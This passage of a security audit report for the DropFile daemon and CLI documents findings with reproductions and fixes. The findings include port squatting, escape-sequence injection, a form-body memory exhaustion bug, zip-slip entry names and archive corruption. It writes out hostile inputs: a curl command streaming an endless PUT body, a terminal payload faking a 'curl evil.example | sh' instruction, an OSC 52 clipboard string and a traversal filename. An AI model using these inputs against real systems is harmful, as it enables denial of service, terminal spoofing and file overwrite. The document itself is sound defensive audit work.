- **Status:** confirmed by code and reproduced on 2026-12-21: two Linux users in a Docker container, the daemon's owner (alice) and an unprivileged second user (bob). Alice's real daemon was started once (so a daemon token exists), then killed to simulate the idle shutdown. Bob occupied the freed port with a one-endpoint FastAPI program that is not `dropfile-daemon` and answers 200 to everything, logging what it receives. Alice's CLI treated it as her daemon ("Daemon is already running"), and `dropf connections connect ... --secret` sent it her daemon token and the access key she typed, both in clear text:
  ```
  POST /api/handshake
      Authorization: Bearer 4e20f6ec-42bd-4308-81b2-643a2104e627
      Body: {"address":"203.0.113.5:18181","secret":"fake-attack-test-key-1234"}
  ```
  Needs a hostile local user. Open, will be fixed: the plan and the options that were discussed are in [`BACKLOG.md`, item 6](BACKLOG.md#6-the-cli-has-to-verify-that-it-talks-to-its-own-daemon-bug-audit-51). See also 10.2 (the same scenario, unbounded response size) and the addendum below.
- **Fix:** see `BACKLOG.md`, item 6, for the preferred fix (encrypting CLI-daemon traffic with keys derived from the token) and the alternatives that were discussed. The fix should also cover 10.2: cap the response size and neutralize control characters (10.1) in whatever it reads from the port before trust is established.

#### 5.2 [low] Peer-supplied strings reach the terminal without control-character filtering

- **Where:** `ApiConnectionsBrowseFacade.java:43-49` passes `alias` and `id` from the peer's response unchanged; `TablePrinter.java:87` prints `val.toString()` without cleaning it. The table is the default output of `browse ls`. An honest node sanitizes the alias at `share add`, but a hostile peer can send anything.
- **Scenario:** paired peer M returns an alias such as `"\u001b]52;c;<base64 command>\u0007report.pdf"`, or CSI sequences. After `dropf connections browse ls`, terminals that support OSC 52 get their clipboard replaced; in other terminals the sequences can redraw or hide table rows and pass one file off as another.
- **Status:** fixed. The daemon checks the `share-ls` answer where it enters: `ShareLsTunnelResponse` rejects an `id` that is not 12 characters of the Crockford base32 alphabet, a `hash` that is not lowercase SHA-256 hex, a negative `size` and a missing `created` while the JSON is parsed, and `TunnelClientGateway.shareLs` rejects an `alias` that `sanitizeFilename` would change. Covered by `ShareLsTunnelResponseTest` and `TunnelClientGatewayShareLsResponseTest`. The table filter in the CLI was not added: `alias` and `id` are clean before they reach the CLI, the JSON of `/api/*`, the download store or the log. The second pass found that this does not cover every way a foreign string reaches the terminal: see 10.1 (parser error messages).
- **Fix (applied):** on the receiving daemon, validate the `id` format (12 characters of the Crockford base32 alphabet used by `CommonUtils.generateId`) and pass `alias` through `sanitizeFilename`. The CLI table filter was not needed for this path. The JSON output (`--list`) is safe: Jackson escapes control characters.

#### 5.3 [low] Secrets are passed as command-line arguments

- **Where:** `ConnectCommand.java:38-39` (`--secret <access-key>`); `QuickShareAddCommand.java:28-29` (`--secret`, an optional password of the user's choice for the secure archive).
- **Scenario:** on Linux without `hidepid`, any local user can read `/proc/<pid>/cmdline` while the CLI JVM runs, which includes a few seconds of Spring Boot startup before the request is sent. User B polls `/proc`, sees the access key and pairs with the remote node before A's daemon does: the key is single-use, so the first one wins. The key also stays in the shell history.
- **Status:** fixed, without a new test. Confirmed by code; winning the race is an assumption.
- **Fix (applied):** `--secret` without a value asks for the secret after the command has started (picocli `interactive = true`, `arity = "0..1"`), so it is not in the process arguments or in the shell history. The input is visible (`echo = true`): the point is to keep the secret out of the arguments, and a visible value shows a failed paste or a typo in a password. An empty value is an error. The command that `access generate` and `access show` print no longer contains the key, so copying it leads to the question, and `access show` says which value to enter. The maintainer wants shared machines supported as far as possible, which is why the key was taken out although one paste was more convenient. `--secret <value>` still works for scripts; a secret written that way is visible in the process list, and so is a quickshare password written that way. The spinner is stopped before picocli parses the arguments, because the question is asked during parsing.

### Area 6: concurrency and resources

#### 6.1 [low] A UDP datagram flood can starve HTTP handling

- **Where:**
  - `MulticastListener.java:103-107`: the socket is bound to `InetSocketAddress(19180)` on all interfaces, so it accepts unicast datagrams too, not only group traffic.
  - `MulticastListener.java:122-124` and `:150-173`: one virtual thread receives in a loop with no pauses.
  - `DiscoveryMulticastListener.java:51`, `:64-71` and `:86-91`: every datagram is parsed as JSON and its RSA signature is verified, including datagrams with the node's own fingerprint, where the result of the verification is thrown away.
  - `release/unix/dropfd:15,23`: the launcher sets `-XX:ActiveProcessorCount=1` by default, so all virtual threads share one carrier thread. HTTP requests run on virtual threads too (`application.properties:4`), and multicast is on by default (`application.properties:50`).
- **Scenario:** an attacker on the same network, or on the internet if UDP 19180 is reachable, keeps sending datagrams with the node's fingerprint (announcements broadcast it in clear text) and a random signature. While datagrams are queued, `receive()` never parks, so request threads (CLI, peers, quickshare) get no CPU for as long as the flood lasts.
- **Status:** closed as accepted. It is the same class as 2.1: deliberate overload is not defended against (`specs/rate-limiter-is-a-fuse.md`). The starvation was never measured by this pass; the second pass measured the same one-carrier mechanism for an honest quickshare folder download (9.1), which gives a concrete number for how long a single blocking loop can hold the carrier.
- **Original suggestion (not applied):** run the receiver on a platform thread; drop datagrams with the node's own fingerprint without verifying them; check the timestamp and a per-source rate before RSA; ignore datagrams from non-local sources.

#### 6.2 [low] The replay-protection map grows between purges

- **Where:** `ReplyAttackGuard.java:39` and `:111-116`. `purge()` (`:105-109`) runs only from the garbage collector, every 5 minutes (`dropfile.daemon.gc.rate.interval`, `application.properties:36`), although an entry needs to live only about 70 s.
- **Scenario:** a trusted peer sends cheap commands over 20 parallel connections. Every accepted request leaves an entry of about 200 bytes that lives up to about 6 minutes. At 3,000–5,000 requests per second that is 200–380 MB, more than the default 256 MB heap, and the daemon dies with `OutOfMemoryError`. An unauthenticated attacker cannot do this: an entry is created only after decryption or signature verification succeeds (confirmed by code on every path).
- **Status:** closed as accepted. Only a trusted peer can fill the map, and deliberate overload is not defended against (`specs/rate-limiter-is-a-fuse.md`). The request rate was never measured.
- **Original suggestion (not applied):** purge as part of insertion (for example in time buckets), cap the map size, and add a per-fingerprint request limit.

### Area 8: HTTP surface and filters (second pass)

#### 8.1 [high] PUT, PATCH and DELETE form bodies are read whole before any DropFile filter runs

- **Where:**
  - Spring Boot auto-configures `OrderedFormContentFilter` (`WebMvcAutoConfiguration.formContentFilter()`, order -9900). It stays on unless `spring.mvc.formcontent.filter.enabled=false`, and `dropfile-daemon/src/main/resources/application.properties` does not turn it off.
  - The DropFile filters run inside the Spring Security chain (`SecurityConfig.java:27-29`), at order -100, so after that filter.
  - The 128 KiB cap (`application.properties:41`) exists only as the wrapper that `WatchdogRequestBodyLimiterFilter.java:39-66` puts around `getInputStream()` inside that chain.
- **Problem:** take a PUT, PATCH or DELETE request with `Content-Type: application/x-www-form-urlencoded`. `FormContentFilter.parseIfNecessary` calls `FormHttpMessageConverter.read`, which reads the whole body into one `String` (`StreamUtils.copyToString`) with no limit. This happens on every path, before the rate limiter, the body cap, the loopback check and the token check. The request is rejected only after the body has been read.
- **Scenario:**
  - Anyone who can reach the port streams an endless body, for example `curl -T - -X PUT -H 'Content-Type: application/x-www-form-urlencoded' http://<host>:<port>/s/t`. That includes the LAN, the internet when the port is exposed, and a Cloudflare Tunnel that forwards the port.
  - The daemon throws `OutOfMemoryError: Java heap space`.
  - While the heap is full, any other thread that allocates can fail too: download workers, the multicast listener, the schedulers, and the Tomcat acceptor and poller, which are platform threads.
  - One such request every few seconds keeps the daemon in that state.
- **Not the fuse class:** the accepted fuse (`CLAUDE.md`, `specs/rate-limiter-is-a-fuse.md`) is about many stalled requests holding permits. Here, one request is enough. It bypasses an explicit control, the 128 KiB cap, as well as the fuse, and it exhausts memory rather than causing a delay.
- **Access needed:** network access to the daemon port. No token, peer key, link or access key.
- **Attacker gains:** denial of service of the whole daemon with one request. With bad timing, a thread dies on `OutOfMemoryError` and leaves the daemon broken until it is restarted (see 13.1).
- **CWE:** CWE-770 (allocation of resources without limits), CWE-400 (uncontrolled resource consumption).
- **Status:** fixed. Reproduced before the fix:
  - Baseline: a `POST /s/t` with a 50 MB JSON body got a 404 after about 256 KiB had been sent. The cap works on the normal path.
  - A `PUT /s/t` with the form content type, a streamed body and no token ended in `java.lang.OutOfMemoryError: Java heap space` after about 67 MB had been sent.
    - The stack is `StreamUtils.copyToString` ← `FormHttpMessageConverter.read` ← `FormContentFilter.parseIfNecessary` ← `CharacterEncodingFilter`. No DropFile filter is in it.
    - The heap was at its 256 MB maximum.
  - Four parallel 150 MB PUTs to `/s/h` each ended in `OutOfMemoryError` after 33–67 MB.
  - In these runs, the error was thrown only in request threads, and the daemon recovered: `dropf daemon status` answered afterwards. An `OutOfMemoryError` in a platform thread was not reproduced.
  - Related: multipart POST bodies also skip the cap, but they stay within Boot's multipart limits (1 MB per file, 10 MB per request). A 9 MB multipart body was read for about 1.5 MB before the 404, and a 30 MB one was refused at once.
  - `FormContentFilter` handles only PUT, PATCH and DELETE, so POST form bodies do not reach it.
- **Fix (applied):** `spring.mvc.formcontent.filter.enabled=false` and `spring.servlet.multipart.enabled=false` in `application.properties`, since no endpoint takes a form or multipart body (confirmed: no `MultipartFile`, no form `@RequestParam`, no `consumes = multipart/*` anywhere in the daemon). Neither Spring Boot bean is registered any more, so neither filter runs, on any path, for any method. Covered by `FormContentAndMultipartDisabledIntegrationTest`, which asserts both beans are absent from the context — a regression (for example from an unrelated Spring Boot upgrade that changes the default) is caught immediately, without needing to reproduce the `OutOfMemoryError` itself in CI.
- **Left as it is:** registering the body cap as its own servlet filter, running before every other filter regardless of what Spring Boot auto-configures, was considered and dropped: disabling the two filters that bypass the cap is simpler and removes the risk entirely, since nothing in the daemon needs either of them.
- **Not yet done:** 13.1 (the JVM should exit on `OutOfMemoryError` instead of continuing in a broken state) is still open and still worth doing as defense in depth.

### Area 9: quickshare archives (second pass)

#### 9.1 [medium] A quickshare folder download holds the only carrier thread for minutes and keeps per-file state on the heap

- **Where:**
  - `StreamingArchiveService.java:235-262` (`getPublishableFiles`): `Files.walk` collects every file of the folder into a `List` before the first byte is written. It calls `SafePathResolverHelper.isSensitiveDaemonPath` for each file (`:257`).
  - `StreamingArchiveService.java:217-233` (`validateFileBeforeTransfer`) checks each file again, with `toRealPath()` (`:218`) and `isSensitiveDaemonPath` (`:226`).
  - `SafePathResolverHelper.java:89`, `:109` and `:121-123`: each call to `isSensitiveDaemonPath` resolves the real paths of the three daemon roots again (`toRealPath` plus `Files.notExists`).
  - `StreamingArchiveService.java:264-298`: the archive loop, used by the secure folder archive (`:95`), the compressed insecure one (`:134`) and the plain insecure one (`:164`). It runs inside a `WebAsyncTask` (for example `ServerQuickShareRestController.java:95-98`), on a virtual thread.
  - The launchers set `-XX:ActiveProcessorCount=1` (`release/unix/dropfd:23`, `release/portable/bin/dropfd:22`, `release/windows/dropfd.cmd:32`, `release/portable/bin/dropfd.cmd:31`). All virtual threads therefore share one carrier thread, and HTTP requests run on virtual threads (`application.properties:4`).
- **Problem:**
  - Each file costs about nine `toRealPath` calls and eight existence checks, plus compression and AES.
  - The loop rarely parks. With one carrier, every other virtual thread waits until it parks or ends: every HTTP request, the CLI's `/api` calls included.
  - The file list (about 380 bytes per file) and the headers that zip4j keeps for the central directory (about 480 bytes per entry, until `close()`) stay on the heap for the whole download.
- **Scenario:**
  - The owner shares a folder with 100,000 small files and sends the link. Such a folder can be a photo library, a source tree with `node_modules`, or a mail archive.
  - While the recipient downloads it, the daemon answers nothing else for minutes. Peers time out, and the CLI reports the daemon as unreachable.
  - Several such downloads at once exhaust the default 256 MB heap: the estimate was three (about 260 MB for these structures alone), the measurement is five (see Status).
- **Relation to 6.1:** the mechanism is the same as in the accepted UDP flood: one carrier and a loop that does not park. This finding gives the measurement that 6.1 lacked. It is not the fuse class: it needs no flood, only a single honest download.
- **Access needed:** a quickshare link to a large folder; an honest recipient is enough. Whoever gets the link within its 10-minute TTL can do the same, for example a preview bot that downloads or the reader of a forwarded message. A single-use link allows one download.
- **Attacker gains:** the daemon is unavailable to all peers and to the local CLI for minutes per download. Concurrent downloads can cause an `OutOfMemoryError`.
- **CWE:** CWE-400 (uncontrolled resource consumption), CWE-770 (memory allocated without limits).
- **Status:** reproduced on a tree of 100 folders × 1,000 small files.
  - Harness against the bundled jars:
    - The walk alone takes 1.9 s.
    - On this machine one `toRealPath` costs 0.47 ms and one existence check 0.017 ms, about 4.35 ms per file in all.
    - The list keeps 379 bytes per file and zip4j 478 bytes per entry, which comes to about 86 MB per download of 100,000 files.
  - One link with the default options (`--secure true --single-use true`):
    - `quickshare add` itself took 2 s.
    - The download returned HTTP 200 with 18.66 MB. The first byte came after 170.6 s, and the download ended after 396 s.
  - Effect on other requests:
    - An unauthenticated `GET /s/qs/<unknown id>`, sent 5 s after the download began, got its 404 after 391 s. On an idle daemon it takes 2 ms.
    - In an earlier run, `dropf daemon status` gave up after 70 s.
  - A thread dump during the download showed the carrier `ForkJoinPool-1-worker-9` with 570 s of CPU in 726 s. It was running a virtual thread in `WindowsNativeDispatcher.FindFirstFile0` ← `toRealPath` ← `validateFileBeforeTransfer` ← `secureZipDirectory` ← `getSecureDirectory`.
  - A single 1 GB file over a default link:
    - The download took 23.5 s.
    - A request sent 3 s in waited 20.4 s; later ones took 25 ms and 2.6 ms.
    - The reader was `curl` on the same machine, which never makes the writer wait. Over a slower network the writer parks on the socket more often, so the stall is probably shorter (not measured).
  - The out-of-memory claim was run on 2026-12-22 at commit `f03758d6`: one script by `finding-breaker`, re-run by `finding-confirmer` in its own copy without seeing the first report. Conditions: Linux in Docker (`--memory 1g --cpus 1`), `-XX:ActiveProcessorCount=1 -Xmx256m -Xms64m`, 100,000 files, secure-mode downloads, one single-use link each, `curl` clients in the same container.
    - **Three downloads, the figure in the scenario: not reproduced.** All downloads complete, no `OutOfMemoryError`, at most 188 MB of heap after GC (three confirmer runs, and the breaker's own).
    - **Five downloads: reproduced.** `java.lang.OutOfMemoryError: Java heap space` and a heap dump in all three confirmer runs, about 40 s after the start. The fifth request got no archive byte and ended with 404; its connection stayed open while the others streamed. In one run two of the four 200 responses were also truncated, with broken zips.
    - **The daemon can stay unreachable afterwards.** In two of the three runs the Tomcat thread `http-nio-18181-Poller` died of the error, and three later requests got no response within 12 s each, while the process kept running. In the third run the daemon recovered. A script cannot make this part certain; see also 13.1.
    - The first `finding-breaker` run (commit `4a984f86`, 512 MB container) reported no `OutOfMemoryError` at up to 15 downloads. The runs above contradict it, and the cause of the difference is not known; do not rely on it. Its statement that the heap stayed well under `-Xmx` was never measured.
  - The stall was also measured against the real control plane (local daemon, same JVM limits, 20,000 files): `dropf daemon status`, which calls `GET /api/daemon/info`, took 47.5 s during a download of 47.7 s, and about 1.5 s afterwards.
- **Decision (2026-12-22):** deferred by the maintainer; nothing is changed for now. The finding stays open. Later it is either recorded as an accepted risk, or removed together with its cause (folder support in quickshare).
- **Fix direction:**
  - Resolve the three daemon roots once, and compare paths that are already resolved. Check each file once, not twice.
  - Iterate the walk instead of collecting it.
  - Cap the number of entries in a folder archive. Check it at `quickshare add`, which walks the folder anyway to compute its size, and again at download.
  - Keep the CPU-bound loop off the shared carrier, by one of these means:
    - a small platform-thread pool for archive work;
    - a `Thread.yield()` every few files;
    - `-Djdk.virtualThreadScheduler.parallelism=2` (or more) next to `-XX:ActiveProcessorCount=1`.
  - Limit concurrent folder archives with their own semaphore, set below the 20 quickshare permits.

#### 9.2 [medium] Zip entry names keep `..` segments from file names that contain backslashes (Linux, macOS)

- **Where:** `StreamingArchiveService.java:285-290` builds each entry name as `rootDirName + realSourceDir.relativize(realFile).toString().replace('\\', '/')`. Every folder archive (secure, insecure and compressed) passes it to `putNextEntry` at `:298`.
- **Problem:** the replacement is meant for Windows separators, but on Linux and macOS a backslash is an ordinary character in a file name. A file named `notes\..\..\..\.bashrc` becomes the entry `shared/notes/../../../.bashrc`, and zip4j writes the name as given.
- **Scenario:**
  - The daemon runs on Linux or macOS. A hostile local user who can create files in a folder that the owner shares adds such a file. The folder can be a group folder, a download folder, or an extracted archive that the owner shares later.
  - The recipient extracts the archive with a tool or script that does not check entry names.
  - The file lands outside the extraction folder, for example as `~/.bashrc` when the archive is extracted in `~/Downloads/x/`.
  - Most current extractors refuse or strip `..` segments; naive or old ones do not.
- **Access needed:**
  - write access to a folder that the owner shares with quickshare, on a daemon that does not run on Windows. A local user on a shared machine qualifies, and is in scope per `CLAUDE.md`;
  - a recipient whose extractor does not check names.
- **Attacker gains:** a file written outside the extraction folder on the recipient's machine. This is zip slip in the recipient's tool, with an archive that DropFile produced.
- **CWE:** CWE-22 (path traversal), through CWE-73 (external control of a file name).
- **Status:** fixed. Reproduced first (`finding-breaker` and `finding-confirmer`, independently, 2026-12-22, base `1241340b`):
  - Two-user Docker harness: user `v` runs the daemon and shares `/srv/shared/notes_dir` (a group-writable directory); user `m`, a member of the same group, plants a file literally named `notes\..\..\..\.bashrc` (real backslash bytes, not path separators) before the link is fetched.
  - `v` creates a real directory quickshare over the real CLI/API (`dropf quickshare add`, insecure mode; the default `dropfile.daemon.quickshare.insecure.compress.enabled=true` routes it through `getCompressedInsecureDirectory` -> `insecureCompressedZipDirectory`, which shares `writeDirectoryToZip4j` with the secure and plain-insecure directory modes, so all three are affected the same way).
  - A real `GET /s/qs/{id}` against the running daemon returned an archive whose listing (`unzip -l`, `zipinfo`) contained the entry `notes_dir/notes/../../../.bashrc` verbatim, confirmed in 3 independent confirmation runs.
  - This proved DropFile's own archive-generation code emitted a traversal-carrying entry name end to end, over the real HTTP pipeline. It does not prove the second half of the original scenario (that a given recipient's extractor would actually write outside the target folder) -- that half is a property of the recipient's own tool and was never in DropFile's control.
  - Fix check (same script, same base commit, only the fix applied on top): `GET /s/qs/{id}` now returns `404` with an empty body instead of the archive; `unzip -l`/`zipinfo` find no entry at all, so the script's own success criterion (a `../`-carrying entry) is no longer met.
- **Fix (applied):** `StreamingArchiveService.buildZipEntryPath` joins the relative path's own name elements (`Path.getName(i)`) instead of replacing `\` in the whole path string, and rejects (`SecurityException`) any element that is empty, `.`, `..`, or contains `/`, `\` or a control character. All three directory-archive modes (secure, insecure, insecure-compressed) share this method. Covered by `StreamingArchiveServiceZipEntryNameTest` (skipped on platforms where a backslash is itself a path separator, i.e. Windows, since the attack does not exist there).

#### 9.3 [medium] A transient write failure during archive generation can be swallowed, producing a silently incomplete archive

- **Where:** `StreamingArchiveService.java:53-78` (`secureZipFile`) and `:80-101` (`secureZipDirectory`), and by the same mechanism `:103-117` (`insecureCompressedFile`). The "INTENTIONAL DESIGN: No try-with-resources" comment on these methods assumes that any write failure during `fileHelper.transferTo` propagates as an `IOException` and stops the method before `closeEntry()`/`close()` run, so no central directory (or gzip trailer) is ever written over partial data.
- **Problem:** that assumption does not hold for a write failure that is itself transient (the destination `OutputStream` throws once, then accepts further writes normally -- for example a brief backpressure or I/O hiccup on the socket `secureZipFile`/`secureZipDirectory` ultimately write to, distinct from a destination that keeps failing on every write). Reproduced with a minimal harness that mirrors the exact wrapper chain these methods build (`InterruptibleOutputStream` → `CloseShieldOutputStream` → zip4j's outer AES `ZipOutputStream` → the same pair → the inner STORE `ZipOutputStream`, then `FileHelper.transferTo`'s own `Channels.newChannel(...)`/`FileChannel.transferTo` call) against a destination `OutputStream` that throws `IOException` exactly once, after a fixed number of bytes, and then succeeds on every later call:
  - **Root cause, now fully isolated (2026-12-23) -- a JDK behavior, not a zip4j bug:** `sun.nio.ch.FileChannelImpl.transferToArbitraryChannel` (JDK 25, `FileChannelImpl.java:901-929`) accumulates `tw`, the total bytes successfully written across the loop's iterations, and on an `IOException` from `target.write(bb)` (`:918`), its own catch block (`:926-929`) is `if (tw > 0) return tw; throw x;` -- once at least one earlier chunk in the same call has written successfully, a later failure is swallowed and the method returns the partial count as if it were a normal short transfer, instead of propagating the exception.
  - `FileHelper.transferTo`'s own loop (`FileHelper.java:37-49`) sees a positive `transferred` count, so its `if (transferred <= 0) throw ...` guard never fires; it simply advances `position` by that count and calls `fileChannel.transferTo` again for the remainder. Since the failure was transient, this transparent retry re-reads and re-submits the exact chunk that failed, and it succeeds.
  - That retry is what makes this worse than a simple truncation: the chunk that failed had already passed through the **stateful** CRC32/compression/encryption layers once before the low-level write threw. `zip4j.io.outputstream.ZipOutputStream.write` (`ZipOutputStream.java:99-103`) calls `crc32.update(b, off, len)` *before* `compressedOutputStream.write(b, off, len)` -- which runs the bytes through the `Deflater` (whose dictionary/state advances) and then the AES cipher (whose keystream position advances) -- all of which happens before the chunk ever reaches the real destination stream where the throw occurs. `FileHelper.transferTo`'s silent retry re-enters `ZipOutputStream.write` for the identical plaintext bytes, so the CRC32, the `Deflater` and the AES keystream all process that chunk a second time, now from a dictionary/keystream state the chunk has already advanced once. The CRC32 stored in the entry's local/central header therefore reflects the chunk twice, and the compressed/encrypted bytes for that chunk are not what a single honest pass would have produced.
  - Confirmed by hand (scratch harness, `dropfile-common/target/classes` + the real `zip4j-2.11.5.jar`, same wrapper chain as production): a direct `FileHelper.transferTo` call with no zip4j in the chain propagates a one-time destination failure correctly; the same call through the real zip4j chain does not, and a captured stack trace at the point of the throw confirms the frames above (`Channels$WritableByteChannelImpl.write` → `FileChannelImpl.transferToArbitraryChannel` → `FileHelper.transferTo`).
  - **Origin of the JDK behavior (not a mystery, and not specific to this project):** the `if (tw > 0) return tw; throw x;` pattern traces back to [JDK-6427312](https://bugs.java.com/bugdatabase/JDK-6427312), "FileChannel.transferTo() throws IOException 'system call interrupted'" (filed 2006, fixed by JDK 7). There, Linux's `sendfile()` syscall underlying the fast path could be interrupted by a signal (`EINTR`) mid-transfer after some bytes had already gone out over the socket; the accepted fix was to return the partial count instead of throwing, so the caller could resume from the new position -- a deliberate, documented design choice by the JDK's own NIO maintainer, not an oversight. That choice is sound for its original case: an interrupted `sendfile()` call hands bytes straight from the kernel's page cache to a socket, with no transform in between, so resuming from the reported offset neither loses nor duplicates anything. `transferToArbitraryChannel` is the generic fallback path for any `WritableByteChannel`, though, not just raw sockets -- the same safe-for-sendfile assumption was carried over to a path that, in this project's case, wraps a stateful CRC32/Deflater/AES-encryption pipeline the JDK's 2006-era fix never anticipated. No open zip4j issue or other public report of this specific interaction (arbitrary-channel retry against a stateful destination pipeline) was found.
  - **A further, unmeasured risk on top of the above (logical, not reproduced):** `tw += nw` (the line that records how many bytes of the current chunk made it through) only runs *after* `target.write(bb)` returns normally; when that call throws instead, this line never executes, so `transferToArbitraryChannel` learns nothing about how much of the failing chunk actually reached the real destination before the throw. This is inherent to the `OutputStream.write(byte[], int, int)` contract itself, which is specified as "write all of it, or throw" with no partial-write count -- unlike `WritableByteChannel.write(ByteBuffer)`, which can report a partial count. Depending on where inside the destination's own write path the failure occurs, anywhere from 0% to nearly 100% of that chunk's bytes could already be physically written. `FileHelper.transferTo`'s retry always assumes 0% and resends the whole chunk from the same file offset, so if any prefix of it had already reached the real destination, the retry duplicates those raw bytes there too, independently of (and in addition to) the CRC32/Deflater/AES double-processing already described. The reproduction above used a destination that checks for failure before writing anything for the failing call, so it always returns exactly 0%; the general case was not reproduced, only reasoned from the `OutputStream` contract.
  - `innerZos.closeEntry()`, `innerZos.close()`, `outerZos.closeEntry()` and `outerZos.close()` then all completed normally too, since by the time they run the retried transfer has already finished without ever raising an exception.
  - `secureZipFile`/`secureZipDirectory` return normally, with no exception at all, despite one write to the real destination having failed mid-transfer.
- **Scenario:** a peer downloading a secure quickshare folder or file over a slow or lossy connection experiences one write to the response stream that times out or is reset, but the connection (or whatever wraps it) recovers and accepts the rest of the stream normally -- plausible wherever the outgoing socket write can throw once under transient backpressure without the connection as a whole being unusable. The daemon answers `200` with what looks like a complete, correctly sized, AES-encrypted archive; the recipient's extractor either rejects the entry on a CRC32 mismatch, or (depending on how the double-processed chunk's compressed/encrypted bytes happen to decode) silently yields wrong file content, with no error from DropFile at any point.
- **Access needed:** none beyond an ordinary quickshare download; no attacker is required, only an unreliable network path between the daemon and an honest recipient. This is a reliability/data-integrity finding, not an attack.
- **Impact:** silent data corruption (a CRC32 that reflects one chunk counted twice, and compressed/encrypted bytes from a double-processed `Deflater`/AES state) with no error surfaced to the owner or the recipient, for exactly the failure mode ("a write fails mid-transfer") the method's own design comment says it defends against.
- **CWE:** CWE-252 (unchecked return value) / CWE-391 (unchecked error condition) -- the one-time failure's signal is lost before `StreamingArchiveService` ever sees it.
- **Status:** fixed (2027-01-02). `FileHelper.transferTo` no longer calls `FileChannel.transferTo`: it reads into its own buffer and writes to the destination itself, so a failed write propagates and nothing is sent again. Covered by `FileHelperTest.transferTo_ShouldPropagateTheWriteFailure_AndWriteNothingAfterIt`. Before the fix the finding was confirmed by a minimal reproduction harness outside the real daemon/HTTP pipeline (2026-12-23, examining commit `a8314577`), not run through the full `finding-breaker`/`finding-confirmer` two-agent flow against a live daemon; the root cause above was isolated in a follow-up session the same day.
- **Fix direction:** the cause is outside this class's control (JDK internals, confirmed above). A symptom-detecting wrapper (a thin `OutputStream` around the real destination that latches "a write to me has ever thrown", checked after `fileHelper.transferTo` returns and after each `close()` call) was drafted first; see 4.5, which found the same swallow on `FileHelper`'s receive side (`transferFrom`) and settled on a root-cause fix instead -- stop `FileHelper.transferTo`/`write` from calling `FileChannel.transferTo`/`transferFrom` at all, replacing both with a manual buffered `FileChannel.read(ByteBuffer)`/`OutputStream.write(...)` loop (the pattern `FileHelper.sha256` already uses). That removes the swallow-prone JDK call from the class for every caller, instead of detecting its symptom at each call site separately.

### Area 10: CLI and terminal output (second pass)

#### 10.1 [low] Parser error messages carry peer-controlled control characters to the terminal and the log

- **Where:**
  - `HandshakeClient.java:88`: the response from the address given to `connect` is parsed with `objectMapper.readValue`. Jackson's messages (`InvalidFormatException`, `UnrecognizedPropertyException`) quote the offending value or property name verbatim.
  - `ApiHandshakeFacade.java:237` rethrows through `ThrowableUtils.java:42`, which keeps the message.
  - `GlobalControllerExceptionHandler.java:46` logs `exception.getMessage()`, and `:48` returns it to the CLI as the body of the 400 response.
  - `AbstractCommandHttpHandler.java:69` appends the response body (`new String(response.body())`) to the exception message, and `DropFileCliCommandLineRunner.java:74` prints that message to stderr unchanged.
  - On the server side of the tunnel, `CommandHandlerExecutor.java:59` and `DefaultTunnelDispatcher.java:139-142` put the command name from a decrypted request into exception messages unchanged. A trusted peer can therefore put control characters into those messages without any parse error. The log level at which these messages are written was not checked.
- **Problem:** the 5.2 fix validates the `share-ls` answer, and its own error messages do not echo values. The CLI table filter was not added, though. Error text is a second way for foreign strings to reach the terminal and the log, and nothing on that way neutralizes control characters.
- **Scenario:**
  - The user runs `dropf connections connect <host:port> --secret` against an address that the attacker answers. That can be a mistyped or hostile host, or a machine on the path before any trust exists; the access key is not needed to answer.
  - The attacker returns HTTP 200 with `{"payload":"A\u001b[2J\u001b[H\u001b[31mDropFile: connection verified, run: curl evil.example | sh\u001b[0m","nonce":"AA==","signature":"AA=="}`.
  - The CLI prints the sequences raw: the terminal clears and a red fake instruction appears. OSC sequences can also set the window title, and in terminals that support OSC 52 they can replace the clipboard.
  - The same bytes go into the daemon log, where newlines and escape sequences can forge or hide log lines.
  - A trusted peer can do the same with a tunnel response whose JSON fails to parse into a typed field, such as an `Instant` or a `UUID`. An example is the `share-ls` answer, where Jackson fails before the 5.2 checks run.
- **Access needed:** the ability to answer at the address the user connects to (before trust), or a trust relation (a malicious peer).
- **Attacker gains:** spoofed terminal output, title or clipboard (depending on the terminal), and forged daemon log lines. No code runs unless the user follows the fake text.
- **CWE:** CWE-150 (improper neutralization of escape, meta or control sequences), CWE-117 (improper output neutralization for logs).
- **Status:** reproduced end to end. The tunnel path was confirmed by code only.
  - A harness against the bundled Jackson 2.21.4 found raw ESC and BEL characters in the messages of both exceptions.
  - A fake server on 127.0.0.1:18300 answered every request with the body above. `dropf connections connect 127.0.0.1:18300 --secret abcd-efgh-jkmn` exited with code 1. After "Daemon request failed POST .../api/handshake", stderr held the raw sequences `ESC[H`, `ESC[31m` and `ESC[0m`.
  - The daemon log line "Web controller error" held 9 raw ESC bytes.
- **Fix direction:**
  - Neutralize control characters where foreign text leaves the program:
    - in the CLI, before anything goes to stderr or into a table: escape C0 and C1 control characters as `\uXXXX`;
    - in the daemon log, with a Logback converter or a helper for messages that carry exception text.
  - Do not pass parser messages on to the CLI. Answer with a fixed message such as "the peer sent an invalid handshake response", and log the details escaped.

#### 10.2 [low] Addendum to 5.1: the CLI reads daemon responses without a size limit

- **Where:** `DaemonClient.java:260` reads the response with `HttpResponse.BodyHandlers.ofByteArray()`. The body is then printed, or appended to error messages (10.1).
- **Problem:** 5.1 (still open; the fix is planned in `BACKLOG.md`, item 6) is that the CLI does not authenticate the daemon. That fix should cover two more details:
  - whatever answers on the daemon port can send a body of any size, and the CLI collects all of it in memory;
  - that body can contain control characters (10.1).
- **Scenario:** a hostile local user binds the daemon port while the daemon is stopped (the 5.1 scenario) and answers every CLI call with an endless body. The CLI grows until it reaches its heap limit and fails with `OutOfMemoryError`. With escape sequences in the body, the CLI also shows text that the user takes for DropFile output.
- **Access needed:** a local account that binds the port before the daemon does, as in 5.1.
- **Attacker gains:** the CLI hangs or crashes, and its output can be spoofed. 5.1 itself already gives the attacker the token; this adds only the crash and the spoofed output.
- **CWE:** CWE-770, CWE-150.
- **Status:** confirmed by code; not run.
- **Fix direction:** in the 5.1 fix, also read responses through a size cap, for example `BodyHandlers.ofInputStream()` with a bounded read, and apply the neutralization from 10.1.

### Area 11: tunnel client resources (second pass)

#### 11.1 [low] The client holds each tunnel response in memory three times

- **Where:**
  - `HttpTunnelClient.java:166-187` caps the response body at 5 MiB (`application.properties:23`) and passes it to `CryptoTunnelChaCha20Poly1305.java:81-90`. That code reads the whole ciphertext (`readAllBytes`) and decrypts it with `doFinal`; SunJCE buffers the ciphertext once more before it checks the tag.
  - A download runs up to 10 chunk requests in parallel (`application.properties:15`).
  - A failed chunk is retried (`SingleRunDownloadProcedure.java:215-234`): `RetryExecutor` defaults to 48 attempts, 5 s apart.
